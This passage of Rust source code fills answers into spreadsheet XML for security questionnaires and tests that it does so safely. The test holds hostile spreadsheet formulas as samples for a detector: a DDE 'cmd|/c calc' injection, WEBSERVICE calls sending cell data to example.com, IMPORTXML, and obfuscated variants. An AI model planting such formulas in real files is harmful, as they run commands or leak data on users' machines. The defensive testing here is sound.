    let style = style.map_or_else(String::new, |style| format!(" s=\"{style}\""));
    match content {
        Content::Number(number) => out.push_str(&format!(
            "<{prefix}c r=\"{name}\"{style}><{prefix}v>{number}</{prefix}v></{prefix}c>"
        )),
        Content::Boolean(value) => out.push_str(&format!(
            "<{prefix}c r=\"{name}\"{style} t=\"b\"><{prefix}v>{}</{prefix}v></{prefix}c>",
            u8::from(*value)
        )),
        Content::Text(text) => {
            let text = quick_xml::escape::escape(text.as_str());
            out.push_str(&format!(
                "<{prefix}c r=\"{name}\"{style} t=\"inlineStr\"><{prefix}is><{prefix}t \
                 xml:space=\"preserve\">{text}</{prefix}t></{prefix}is></{prefix}c>"
            ));
        }
    }
}

/// A style is an index into the workbook's styles.
fn style_index(style: Option<String>) -> Option<String> {
    style.filter(|style| !style.is_empty() && style.bytes().all(|byte| byte.is_ascii_digit()))
}

/// The sheet with `changes` in their cells and every other byte as it was. A cell that was there
/// keeps its style; a new one takes its row's or its column's.
fn fill_sheet(xml: &str, changes: &Changes) -> Option<String> {
    let mut changes = changes.clone();
    let mut reader = Reader::from_str(xml);
    let mut out = String::with_capacity(xml.len());
    // Everything before `copied` is in `out`.
    let mut copied = 0;
    let mut column_styles: Vec<(u32, u32, String)> = Vec::new();
    let mut row_number = 0u32;
    let mut row_style = None;
    let mut row_prefix = String::new();
    let mut left: BTreeMap<u32, Content> = BTreeMap::new();
    // The last cell read in an answered row: cells out of order could hide one that is there.
    let mut in_answered = false;
    let mut last_column = None;
    // The answered cell being read: where its content goes and its style.
    let mut replacing: Option<(u32, String, Option<String>)> = None;
    loop {
        let start = usize::try_from(reader.buffer_position()).ok()?;
        let event = reader.read_event().ok()?;
        let end = usize::try_from(reader.buffer_position()).ok()?;
        let is_empty = matches!(event, Event::Empty(_));
        let style_of = |column: u32| {
            row_style.clone().or_else(|| {
                column_styles
                    .iter()
                    .find(|(from, to, _)| (*from..=*to).contains(&(column + 1)))
                    .map(|(_, _, style)| style.clone())
            })
        };
        match event {
            Event::Start(element) | Event::Empty(element) => match element.local_name().as_ref() {
                "col" => {
                    if column_styles.len() >= RANGES_MAX {
                        return None;
                    }
                    if let Some(style) = style_index(attribute(&element, "style")) {
                        column_styles.push((
                            attribute(&element, "min")?.parse().ok()?,
                            attribute(&element, "max")?.parse().ok()?,
                            style,
                        ));
                    }
                }
                "row" => {
                    let earlier = row_number;
                    row_number = match attribute(&element, "r") {
                        Some(number) => number.parse().ok()?,
                        None => earlier.checked_add(1)?,
                    };
                    // Two rows with one number would show the answer in one and not the other.
                    if row_number <= earlier {
                        return None;
                    }
                    in_answered = false;
                    let is_set = |name: &str| {
                        attribute(&element, name)
                            .is_some_and(|value| matches!(value.as_str(), "1" | "true"))
                    };
                    row_style = is_set("customFormat")
                        .then(|| style_index(attribute(&element, "s")))
                        .flatten();
                    row_prefix = prefix(&element);
                    // A row with a question is never empty.
                    if !is_empty && let Some(answers) = changes.remove(&row_number) {
                        left = answers;
                        in_answered = true;
                        last_column = None;
                        out.push_str(&xml[copied..start]);
                        // A height nobody set by hand is measured again, so a long answer shows.
                        let removed: &[&str] = if is_set("customHeight") {
                            &["spans"]
                        } else {
                            &["spans", "ht"]
                        };
                        out.push_str(&tag(&element, removed, &[], false)?);
                        copied = end;
                    }
                }
                "c" if in_answered => {
                    let (column, row) = cell_position(&attribute(&element, "r")?)?;
                    if row != row_number || last_column.is_some_and(|last| column <= last) {
                        return None;
                    }
                    last_column = Some(column);
                    if left.is_empty() {
                        continue;
                    }
                    out.push_str(&xml[copied..start]);
                    copied = start;
                    write_before(
                        &mut out,
                        &mut left,
                        Some(column),
                        row,
                        &row_prefix,
                        &style_of,
                    );
                    if left.contains_key(&column) {
                        let style = style_index(attribute(&element, "s"));
                        if is_empty {
                            let content = left.remove(&column)?;
                            write_cell(
                                &mut out,
                                row,
                                column,
                                &row_prefix,
                                style.as_deref(),
                                &content,
                            );
                            copied = end;
                        } else {
                            replacing = Some((column, row_prefix.clone(), style));
                        }
                    }
                }
                // Never over a formula, whatever was found when the file was read.
                "f" if replacing.is_some() => return None,
                _ => {}
            },
            Event::End(element) => match element.local_name().as_ref() {
                "c" => {
                    if let Some((column, prefix, style)) = replacing.take() {
                        let content = left.remove(&column)?;
                        write_cell(
                            &mut out,
                            row_number,
                            column,
                            &prefix,
                            style.as_deref(),
                            &content,
                        );
                        copied = end;
                    }
                }
                "row" if !left.is_empty() => {
                    out.push_str(&xml[copied..start]);
                    copied = start;
                    write_before(
                        &mut out,
                        &mut left,
                        None,
                        row_number,
                        &row_prefix,
                        &style_of,
                    );
                }
                _ => {}
            },
            Event::Eof => break,
            _ => {}
        }
    }
    out.push_str(&xml[copied..]);
    changes.is_empty().then_some(out)
}

#[cfg(test)]
pub(super) mod tests {
    use super::*;
    use crate::framework_packs::publisher::fixtures::zip;
    use crate::security_questionnaires::parse::parse;

    const SHEET: &str = r#"<x:worksheet xmlns:x="http://schemas.openxmlformats.org/spreadsheetml/2006/main"><x:cols><x:col min="3" max="3" width="20" style="4"/></x:cols><x:sheetData><x:row r="1"><x:c r="A1" t="str"><x:v>Question</x:v></x:c><x:c r="B1" t="str"><x:v>Score</x:v></x:c><x:c r="C1" t="str"><x:v>Answer (Yes/No)</x:v></x:c><x:c r="D1" t="str"><x:v>Comments</x:v></x:c></x:row><x:row r="2" ht="15"><x:c r="A2" t="str"><x:v>Dropdown?</x:v></x:c><x:c r="D2" s="7"/></x:row><x:row r="3"><x:c r="A3" t="str"><x:v>Text?</x:v></x:c><x:c r="C3" s="5" t="str"><x:v>Fill in</x:v></x:c><x:c r="E3"><x:f>LEN(C3)</x:f><x:v>7</x:v></x:c></x:row><x:row r="4"><x:c r="A4" t="str"><x:v>Formula?</x:v></x:c><x:c r="C4"><x:f>B4</x:f><x:v>0</x:v></x:c></x:row><x:row r="5"><x:c r="A5" t="str"><x:v>Merged?</x:v></x:c></x:row><x:row r="6"><x:c r="A6" t="str"><x:v>With the one above?</x:v></x:c></x:row><x:row r="7"><x:c r="A7" t="str"><x:v>Unreadable list?</x:v></x:c></x:row><x:row r="8"><x:c r="A8" t="str"><x:v>Merged with guidance?</x:v></x:c><x:c r="B8" t="str"><x:v>Describe it</x:v></x:c></x:row></x:sheetData><x:mergeCells><x:mergeCell ref="B8:C8"/><x:mergeCell ref="C5:C6"/></x:mergeCells><x:dataValidations><x:dataValidation type="list" sqref="C7"><x:formula1>INDIRECT("x")</x:formula1></x:dataValidation></x:dataValidations><x:extLst><x14:dataValidation xmlns:x14="u" type="list"><x14:formula1><xm:f xmlns:xm="m">'My lists'!$A$1:$A$3</xm:f></x14:formula1><xm:sqref xmlns:xm="m">C2</xm:sqref></x14:dataValidation></x:extLst></x:worksheet>"#;

    fn book() -> Vec<u8> {
        zip(&[
            (
                "[Content_Types].xml",
                r#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/vnd.openxmlformats-officedocument.spreadsheetml.sheet.main+xml"/></Types>"#,
            ),
            (
                "xl/workbook.xml",
                r#"<workbook><sheets><sheet name="Review" id="a"/><sheet name="My lists" id="b"/></sheets></workbook>"#,
            ),
            (
                "xl/_rels/workbook.xml.rels",
                r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="a" Type="worksheet" Target="worksheets/sheet1.xml"/><Relationship Id="b" Type="worksheet" Target="worksheets/sheet2.xml"/></Relationships>"#,
            ),
            ("xl/worksheets/sheet1.xml", SHEET),
            (
                "xl/worksheets/sheet2.xml",
                r#"<worksheet><sheetData><row r="1"><c r="A1" t="str"><v>Yes</v></c></row><row r="3"><c r="A3" t="str"><v>No</v></c></row></sheetData></worksheet>"#,
            ),
        ])
    }

    /// Run by the export test: the workbook is the other way the answers leave.
    pub fn only_the_answer_cells_change_and_no_answer_becomes_a_formula() {
        let asked = locate(book(), false, &parse(book()).unwrap());
        let place = |cell: &str, comment: Option<&str>| AnswerPlace::Cell {
            sheet: "Review".into(),
            cell: cell.into(),
            comment_cell: comment.map(str::to_owned),
            header: Some("Answer (Yes/No)".into()),
            comment_header: Some("Comments".into()),
            hidden: false,
            replaces: (cell == "C3").then(|| "Fill in".to_owned()),
        };
        let found: Vec<_> = asked.iter().map(|asked| asked.place.clone()).collect();
        // A formula, a cell shared by two questions, a dropdown nobody can read and a cell joined to
        // the customer's own text take no answer.
        assert_eq!(
            found,
            [
                Some(place("C2", Some("D2"))),
                Some(place("C3", Some("D3"))),
                None,
                None,
                None,
                None,
                None
            ]
        );
        // However a file spells one sheet's name, the sheet is held in memory once.
        let mut lists = Lists {
            book: &mut Workbook::open(book()).unwrap(),
            names: HashMap::new(),
            sheets: HashMap::new(),
            read: HashMap::new(),
            bytes_left: LIST_SHEETS_BYTES_MAX,
            left: LIST_CELLS_MAX,
        };
        for list in ["'My lists'!$A$1:$A$3", "'mY LISTS'!$A$1"] {
            assert!(lists.choices("Review", list, (0, 0)).is_some());
        }
        assert_eq!(lists.sheets.len(), 1);
        assert_eq!(asked[0].choices, ["Yes", "No"]);
        assert!(asked[1].choices.is_empty());

        let filling = |place, choice: Option<&str>, answer: &str| Filling {
            place,
            choice: choice.map(str::to_owned),
            answer: answer.into(),
        };
        let filled = fill(
            book(),
            vec![
                filling(place("C2", Some("D2")), Some("Yes"), "Since <2024> & on"),
                filling(place("C3", Some("D3")), None, "=1+1"),
            ],
        )
        .unwrap();
        let mut after = Workbook::open(filled).unwrap();
        let expected = SHEET
            .replace(r#"<x:row r="2" ht="15">"#, r#"<x:row r="2">"#)
            .replace(
                r#"<x:c r="D2" s="7"/>"#,
                r#"<x:c r="C2" s="4" t="inlineStr"><x:is><x:t xml:space="preserve">Yes</x:t></x:is></x:c><x:c r="D2" s="7" t="inlineStr"><x:is><x:t xml:space="preserve">Since &lt;2024&gt; &amp; on</x:t></x:is></x:c>"#,
            )
            .replace(
                r#"<x:c r="C3" s="5" t="str"><x:v>Fill in</x:v></x:c>"#,
                r#"<x:c r="C3" s="5" t="inlineStr"><x:is><x:t xml:space="preserve">=1+1</x:t></x:is></x:c>"#,
            );
        assert_eq!(after.sheet_part("Review").unwrap().1, expected);
        // The customer's own formulas are worked out again when the file is opened.
        assert!(
            after
                .part("xl/workbook.xml")
                .unwrap()
                .contains(r#"</sheets><calcPr fullCalcOnLoad="1"/>"#)
        );
        // TRUE and a choice with a comma go in as the dropdown offers them.
        let listed = "<x12ac:list>TRUE,\"Yes, partly\"</x12ac:list>";
        assert_eq!(
            Rules::read(&format!(
                "<dataValidation type=\"list\" sqref=\"A1\">{listed}</dataValidation>"
            ))
            .and_then(|rules| listed_choices(rules.validations[0].listed.as_ref()?)),
            Some(vec!["TRUE".to_owned(), "Yes, partly".to_owned()])
        );
        assert_eq!(Content::choice("TRUE"), Content::Boolean(true));
        // A file that would fetch, run or send something is not given back.
        for formula in [
            "1+_xlfn.WEBSERVICE(\"https://example.com/\"&amp;B4)",
            "cmd|'/c calc'!A0",
            "'C:\\[Book.xlsx]Sheet'!A1",
            "IFERROR(__xludf.DUMMYFUNCTION(\"IF(A1,\"\"Don't\"\",IMPORTXML(B2))\"),0)",
        ] {
            let sheet = SHEET.replace("B4<", &format!("{formula}<"));
            assert!(!is_inert(
                &zip(&[("xl/worksheets/a.dat", &sheet)]),
                true,
                Kind::Workbook
            ));
        }
        for sheet in [
            "<?xml version='1.0' encoding=\"UTF-7\"?><f>+AFc-EBSERVICE(A1)</f>",
            r#"<f>=WEB_x0053_ERVICE("https://example.com/"&amp;B2)</f>"#,
            "<f>IMPORTTEXT(A1)</f>",
            r#"<f>IF(A1="_x0022_",WEBSERVICE(A1),"_x0022_")</f>"#,
            "<f>WEBSERVICE(A1)<f></f></f>",
            "<f><f><f>A1</f></f></f>",
            r#"<f>DUMMYFUNCTION("DUMMYFUNCTION(""A1"")")</f>"#,
            "<f><v>\"</v>WEBSERVICE(A1)</f>",
            "<f>\"<f>WEBSERVICE(A1)</f></f>",
            r#"<cfvo type="formula" val="WEBSERVICE(&quot;https://example.com&quot;)"/>"#,
        ] {
            assert!(!is_inert(
                &zip(&[("xl/worksheets/a.xml", sheet)]),
                true,
                Kind::Workbook
            ));
        }
        for kind in ["externalLink", "oleObject", "connections"] {
            let relations =
                format!("<Relationships><Relationship Type=\"x/{kind}\"/></Relationships>");
            assert!(!is_inert(
                &zip(&[("xl/_rels/a.rels", &relations)]),
                true,
                Kind::Workbook
            ));
        }
        // One that Google Sheets kept as a text may work with the workbook's own cells.
        let own = r#"<f>IFERROR(__xludf.DUMMYFUNCTION("JOIN(""|"",A1:A3)&amp;"&amp;"""Image (a)"""),"a|b")</f>"#;
        assert!(is_inert(
            &zip(&[("xl/worksheets/a.xml", own)]),
            true,
            Kind::Workbook
        ));
        let line_ends = r#"<f>SUBSTITUTE('My_x0020_sheet'!A1,"_x000D_","")</f>"#;
        assert!(is_inert(
            &zip(&[("xl/worksheets/a.xml", line_ends)]),
            true,
            Kind::Workbook
        ));
        // Excel for Mac stores its page setup as a property list.
        let setup = r#"<?xml version="1.0" encoding="UTF-8"?><!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd"><plist version="1.0"><dict/></plist>"#;
        assert!(is_inert(
            &zip(&[("xl/printerSettings/a.bin", setup)]),
            true,
            Kind::Workbook
        ));
        // A place that turns out to hold a formula is refused.
        assert!(fill(book(), vec![filling(place("C4", None), None, "x")]).is_none());
    }
}
